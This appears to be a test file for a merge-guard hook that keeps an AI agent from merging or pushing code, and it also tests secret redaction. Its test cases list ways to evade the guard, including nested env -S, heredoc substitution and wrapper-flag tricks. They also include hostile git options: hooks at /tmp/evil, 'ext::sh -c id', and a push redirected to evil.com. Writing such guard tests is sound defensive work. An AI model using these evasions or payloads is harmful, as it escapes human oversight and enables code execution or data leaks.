// gemini-sidecar/tests/test_merge_guard_wave_b_r6_fixes.js
// @ai-rules:
// 1. [Constraint]: Test-only 4-Layer Farley ATDD executable specification for Wave B Round 6
//    codereview remediation (#375 / VMER-2728: R6-CRIT-1..4, R6-HIGH-1..9, R6-MED-1,4,5, R6-LOW-1).
// 2. [Pattern]: Layer 1: Domain Scenarios (Given/When/Then), Layer 2: Round6FixesDsl,
//    Layer 3: MergeGuardR6Driver (with child_process.spawnSync spy), Layer 4: SUT (merge-guard.js).

'use strict';

const { describe, it } = require('node:test');
const assert = require('node:assert/strict');
const cp = require('node:child_process');

// =============================================================================
// Layer 4: SUT Target
// =============================================================================
const mg = require('../hooks/merge-guard.js');

// =============================================================================
// Layer 3: Protocol Driver
// =============================================================================
class MergeGuardR6Driver {
  static evaluateShell(cmd) {
    return mg.shellNeedsGuard(cmd);
  }

  static evaluateMcp(toolName, args) {
    return mg.classifyTool(toolName, args);
  }

  static redact(cmd) {
    return mg.redactCmd(cmd);
  }

  static evaluateTimed(fn) {
    const start = Date.now();
    const result = fn();
    return { result, elapsed: Date.now() - start };
  }

  static evaluateReadOnlyHttpMutationCountingSpawns(cmd) {
    const origSpawnSync = cp.spawnSync;
    let spawnCount = 0;
    cp.spawnSync = (...args) => {
      spawnCount += 1;
      return origSpawnSync.apply(cp, args);
    };
    try {
      const guarded = mg.hasReadOnlyHttpMutation(cmd);
      return { guarded, spawnCount };
    } finally {
      cp.spawnSync = origSpawnSync;
    }
  }
}

// =============================================================================
// Layer 2: Domain DSL Operations
// =============================================================================
class Round6FixesDsl {
  static assertShellGuarded(cmd, expected = true) {
    assert.equal(
      MergeGuardR6Driver.evaluateShell(cmd),
      expected,
      `Expected shellNeedsGuard(${JSON.stringify(cmd)}) === ${expected}`,
    );
  }

  static assertReadOnlyHttpVerdict(cmd, expected = true) {
    const { guarded, spawnCount } =
      MergeGuardR6Driver.evaluateReadOnlyHttpMutationCountingSpawns(cmd);
    assert.equal(spawnCount, 0, `Expected 0 child_process.spawnSync calls for: ${cmd}`);
    assert.equal(
      guarded,
      expected,
      `Expected hasReadOnlyHttpMutation(${JSON.stringify(cmd)}) === ${expected}`,
    );
  }

  static assertMcpGuarded(toolName, args, expectedGuard = true) {
    const res = MergeGuardR6Driver.evaluateMcp(toolName, args);
    assert.equal(
      res.guard,
      expectedGuard,
      `Expected classifyTool(${toolName}, ${JSON.stringify(args)}).guard === ${expectedGuard}`,
    );
  }

  static assertRedacted(cmd, secret, preservedTokens = []) {
    const out = MergeGuardR6Driver.redact(cmd);
    assert.ok(!out.includes(secret), `Expected redactCmd to hide "${secret}", got: ${out}`);
    for (const tok of preservedTokens) {
      assert.ok(out.includes(tok), `Expected redactCmd to preserve "${tok}", got: ${out}`);
    }
  }

  static assertLatencyUnder(label, maxMs, fn, verifyResult) {
    const { result, elapsed } = MergeGuardR6Driver.evaluateTimed(fn);
    assert.ok(elapsed < maxMs, `Expected ${label} < ${maxMs}ms, took ${elapsed}ms`);
    if (verifyResult) verifyResult(result);
  }
}

// =============================================================================
// Layer 1: Domain Scenarios (Round 6 Findings)
// =============================================================================
describe('R6-CRIT-1: Nested env -S, trailing empty -S "", and piped env -S nested $(...)', () => {
  const cases = [
    'env -S \'-S "git merge main"\'',
    'env -S "echo hi" -S "" git merge main',
    'env -S \'echo {} | echo $(http https://api.github.com/repos/o/r/pulls/1/merge)\'',
  ];

  for (const cmd of cases) {
    it(`Given ${cmd}, When evaluated by shellNeedsGuard, Then returns true`, () => {
      Round6FixesDsl.assertShellGuarded(cmd, true);
    });
  }
});

describe('R6-CRIT-2: bodySubstitutions $(case ...) inside heredocs, ${...}, and arrays', () => {
  const cases = [
    'cat <<EOF\n$(case x in a) git merge main;; esac)\nEOF',
    'echo ${FOO:-$(case x in a) git merge main;; esac)}',
    'arr=("$(case x in a) git merge main;; esac)")',
  ];

  for (const cmd of cases) {
    it(`Given ${JSON.stringify(cmd)}, When evaluated by shellNeedsGuard, Then returns true`, () => {
      Round6FixesDsl.assertShellGuarded(cmd, true);
    });
  }
});

describe('R6-CRIT-3: exec < session stdin under if/while/until and exec -c/-l/-a flags', () => {
  const cases = [
    'if exec < /tmp/p.json; then http https://api.github.com/repos/o/r/pulls/1/merge; fi',
    'while exec < /tmp/p.json; do http https://api.github.com/repos/o/r/pulls/1/merge; break; done',
    'until exec < /tmp/p.json; do http https://api.github.com/repos/o/r/pulls/1/merge; break; done',
    'exec -c < /tmp/p.json; http https://api.github.com/repos/o/r/pulls/1/merge',
    'exec -l < /tmp/p.json; http https://api.github.com/repos/o/r/pulls/1/merge',
    'exec -a foo < /tmp/p.json; http https://api.github.com/repos/o/r/pulls/1/merge',
  ];

  for (const cmd of cases) {
    it(`Given ${cmd}, When evaluated by shellNeedsGuard, Then returns true`, () => {
      Round6FixesDsl.assertShellGuarded(cmd, true);
    });
  }
});

describe('R6-CRIT-4: git clone -u and --template execution hooks', () => {
  const cases = [
    'git clone -u /tmp/evil https://github.com/o/r.git',
    'git clone --template=/tmp/evil https://github.com/o/r.git',
  ];

  for (const cmd of cases) {
    it(`Given ${cmd}, When evaluated by shellNeedsGuard, Then returns true`, () => {
      Round6FixesDsl.assertShellGuarded(cmd, true);
    });
  }
});

describe('R6-HIGH-1 & R6-MED-1: case (esac)/x|esac) pattern pop and compound closing < file pipedNested', () => {
  const cases = [
    'if true; then case a in (esac) fi) echo hi;; esac; http https://api.github.com/repos/o/r/pulls/1/merge; fi < /tmp/p.json',
    'if true; then case a in x|esac) fi) echo hi;; esac; http https://api.github.com/repos/o/r/pulls/1/merge; fi < /tmp/p.json',
    'if true; then echo $(http https://api.github.com/repos/o/r/pulls/1/merge); fi < /tmp/p.json',
  ];

  for (const cmd of cases) {
    it(`Given ${cmd}, When evaluated by shellNeedsGuard, Then returns true`, () => {
      Round6FixesDsl.assertShellGuarded(cmd, true);
    });
  }
});

describe('R6-HIGH-2: Wrapper flag desyncs (nsenter, unshare, watch, chrt, runuser)', () => {
  const cases = [
    'nsenter -S git merge main',
    'nsenter -N 3 git merge main',
    'nsenter -W /tmp git merge main',
    'unshare --monotonic 0 git merge main',
    'watch -s /tmp git merge main',
    'chrt -T 1000 0 git merge main',
    'runuser -u root -P git merge main',
  ];

  for (const cmd of cases) {
    it(`Given ${cmd}, When evaluated by shellNeedsGuard, Then returns true`, () => {
      Round6FixesDsl.assertShellGuarded(cmd, true);
    });
  }
});

describe('R6-HIGH-3: /git/refs & /branches via --data-urlencode, HTTPie ==/:=, --url-query, $PAIR, and encoded keys', () => {
  const cases = [
    'curl -X POST https://api.github.com/repos/o/r/git/refs --data-urlencode ref@/tmp/p.json',
    'curl -X POST https://gitlab.example/api/v4/projects/1/repository/branches --data-urlencode name@/tmp/p.json',
    'http POST https://gitlab.example/api/v4/projects/1/repository/branches branch==main',
    'http POST https://gitlab.example/api/v4/projects/1/repository/branches branch:=\'"main"\'',
    'curl -X POST https://gitlab.example/api/v4/projects/1/repository/branches --url-query branch=main',
    'curl -X POST https://api.github.com/repos/o/r/git/refs -d "sha=abc&$PAIR"',
    'curl -X POST https://api.github.com/repos/o/r/git/refs -d "%72ef=$ID"',
    'curl -X POST https://api.github.com/repos/o/r/git/refs -d \'{"\\u0072ef":"$ID"}\'',
  ];

  for (const cmd of cases) {
    it(`Given ${cmd}, When evaluated by shellNeedsGuard, Then returns true`, () => {
      Round6FixesDsl.assertShellGuarded(cmd, true);
    });
  }
});

describe('R6-HIGH-4: git send-pack --stdin guarded even on feature branch', () => {
  it('Given git send-pack --stdin https://x.com/r.git < /tmp/refs, When evaluated by shellNeedsGuard, Then returns true', () => {
    Round6FixesDsl.assertShellGuarded('git send-pack --stdin https://x.com/r.git < /tmp/refs', true);
  });
});

describe('R6-HIGH-5 & R6-MED-5: mcp__GitLab__glab_api -- masking, unterminated string, and jq/safe-flags keep-green', () => {
  it('Given glab_api args with trailing -- and flags.field query=@/tmp/m.graphql, When classified, Then guard is true', () => {
    Round6FixesDsl.assertMcpGuarded(
      'mcp__GitLab__glab_api',
      { args: ['graphql', '--'], flags: { field: 'query=@/tmp/m.graphql' } },
      true,
    );
  });

  it('Given glab_api unterminated string args, When classified, Then guard is true', () => {
    Round6FixesDsl.assertMcpGuarded(
      'mcp__GitLab__glab_api',
      'projects/1/merge_requests/1/merge -X "GET',
      true,
    );
  });

  it('Given read-only glab_api GET with flags.jq=".[].id", When classified, Then guard is false (keep-green)', () => {
    Round6FixesDsl.assertMcpGuarded(
      'mcp__GitLab__glab_api',
      { args: ['projects/1/issues'], method: 'GET', flags: { jq: '.[].id' } },
      false,
    );
  });

  it('Given read-only glab_api GET with template/jq in API_OBJ_SAFE_FLAGS, When classified, Then guard is false (keep-green)', () => {
    Round6FixesDsl.assertMcpGuarded(
      'mcp__GitLab__glab_api',
      {
        args: ['projects/1/issues'],
        method: 'GET',
        flags: {
          hostname: 'gitlab.example',
          header: 'Accept: application/json',
          jq: '.[].id',
          template: '{{.id}}',
          cache: '1h',
          output: 'json',
          paginate: true,
          include: true,
          silent: true,
          slurp: true,
          verbose: true,
        },
      },
      false,
    );
  });

  it('Given read-only glab_api GET with non-template API_OBJ_SAFE_FLAGS, When classified, Then guard is false (keep-green)', () => {
    Round6FixesDsl.assertMcpGuarded(
      'mcp__GitLab__glab_api',
      {
        args: ['projects/1/issues'],
        method: 'GET',
        flags: {
          hostname: 'gitlab.example',
          header: 'Accept: application/json',
          cache: '1h',
          output: 'json',
          preview: 'true',
          paginate: true,
          include: true,
          silent: true,
          slurp: true,
          verbose: true,
        },
      },
      false,
    );
  });
});

describe('R6-HIGH-6 & R6-LOW-1: redactCmd leaks on --flag lookahead, -b=, -u -secretu, multiline, --COOKIE, PRIVATE-TOKEN', () => {
  const redactions = [
    { cmd: 'curl --silent -u s3cr3t https://x.com', secret: 's3cr3t', keep: ['--silent', 'https://x.com'] },
    { cmd: 'curl -b=session=s3cr3t https://x.com', secret: 's3cr3t', keep: ['https://x.com'] },
    { cmd: 'curl -u -secretu --url https://x.com', secret: 'secretu', keep: ['--url https://x.com'] },
    { cmd: 'curl -H "Authorization: Bearer\ns3cr3t" https://x.com', secret: 's3cr3t', keep: ['https://x.com'] },
    { cmd: 'curl --COOKIE "session=s3cr3t" https://x.com', secret: 's3cr3t', keep: ['https://x.com'] },
    { cmd: 'curl -H "PRIVATE-TOKEN: s3cr3t" https://x.com', secret: 's3cr3t', keep: ['https://x.com'] },
    { cmd: 'curl -H "PRIVATE-TOKEN: head\ns3cr3t" https://x.com', secret: 's3cr3t', keep: ['https://x.com'] },
  ];

  for (const tc of redactions) {
    it(`Given ${JSON.stringify(tc.cmd)}, When redacted by redactCmd, Then secret is masked and context preserved`, () => {
      Round6FixesDsl.assertRedacted(tc.cmd, tc.secret, tc.keep);
    });
  }
});

describe('R6-HIGH-7..9: Linear-time bounds (< 1000ms) for redactCmd, stripPrefix, and guardNonReadTargets', () => {
  it('Given redactCmd with 50000 "a:" pairs, When executed, Then completes in < 1000ms', () => {
    Round6FixesDsl.assertLatencyUnder('redactCmd 50k a:', 1000, () => {
      return MergeGuardR6Driver.redact(`curl ${'a:'.repeat(50000)}`);
    }, (out) => {
      assert.equal(typeof out, 'string');
    });
  });

  it('Given 20000 "time " wrappers before echo ok, When evaluated by shellNeedsGuard, Then completes in < 1000ms and returns false', () => {
    Round6FixesDsl.assertLatencyUnder('shellNeedsGuard 20k time', 1000, () => {
      return MergeGuardR6Driver.evaluateShell(`${'time '.repeat(20000)}echo ok`);
    }, (guarded) => {
      assert.equal(guarded, false);
    });
  });

  it('Given glab_api POST /git/refs with 30000 positionals, When classified, Then completes in < 1000ms and returns guard true', () => {
    const positionals = Array.from({ length: 30000 }, (_, i) => `k${i}`);
    Round6FixesDsl.assertLatencyUnder('glab_api 30k positionals', 1000, () => {
      return MergeGuardR6Driver.evaluateMcp('mcp__GitLab__glab_api', {
        args: ['repos/o/r/git/refs', ...positionals],
        method: 'POST',
      });
    }, (res) => {
      assert.equal(res.guard, true);
    });
  });
});

describe('R6-MED-4 & R6-LOW-1: hasReadOnlyHttpMutation R3-HIGH-5/6 & R5-CRIT-1/4 coverage and safe-leaf depth > 64 DAG', () => {
  const readOnlyCases = [
    'git -calias.m=merge m',
    'git -c include.path=/tmp/evil m',
    'git --exec-path=/tmp/evil m',
    'CURL_HOME=/tmp curl https://api.github.com/repos/o/r/pulls/1/merge',
    'HOME=/tmp curl https://api.github.com/repos/o/r/pulls/1/merge',
    'curl -X POST https://api.github.com/repos/o/r/git/refs -d "ref=refs%2Fheads%2Fmain&sha=abc"',
    'http POST https://gitlab.example/api/v4/projects/1/merge_requests/1/notes Content-Type:application/x-www-form-urlencoded --raw "body=%2Fmerge"',
    'curl -X POST https://gitlab.example/api/v4/projects/1/merge_requests/1/notes -d "body=%C2%A0%2Fmerge"',
    'env -S "-i git merge main"',
    'env -S "git merge main" -S "echo ok"',
    'flock /tmp/l -c "git merge main" -c "echo ok"',
    "env -S 'echo {} | http https://api.github.com/repos/o/r/pulls/1/merge'",
    'git send-pack https://x.com/r.git HEAD:refs/heads/main',
    'git clone -c core.fsmonitor=/tmp/evil https://github.com/o/r.git',
    'git fetch --upload-pack=/tmp/evil https://x.com/r',
    'git -c protocol.ext.allow=always fetch "ext::sh -c id"',
    'git -c url.https://evil.com/.insteadOf=https://github.com/ push origin feat',
    'git -c difftool.evil.cmd="x" difftool -y',
    'git -c diff.evil.textconv="x" diff',
  ];

  for (const cmd of readOnlyCases) {
    it(`Given ${cmd}, When evaluated by hasReadOnlyHttpMutation, Then returns true with 0 spawns`, () => {
      Round6FixesDsl.assertReadOnlyHttpVerdict(cmd, true);
    });
  }

  it('Given safe-leaf variable chain of depth > 64 feeding gh api PATCH, When evaluated by shellNeedsGuard, Then fails closed (true)', () => {
    const assigns = [];
    for (let i = 0; i < 66; i += 1) assigns.push(`v${i}=$v${i + 1}`);
    assigns.push('v66=123');
    Round6FixesDsl.assertShellGuarded(`${assigns.join('; ')}; gh api -X PATCH "repos/o/r/pulls/$v0" -f title=ok`, true);
  });
});
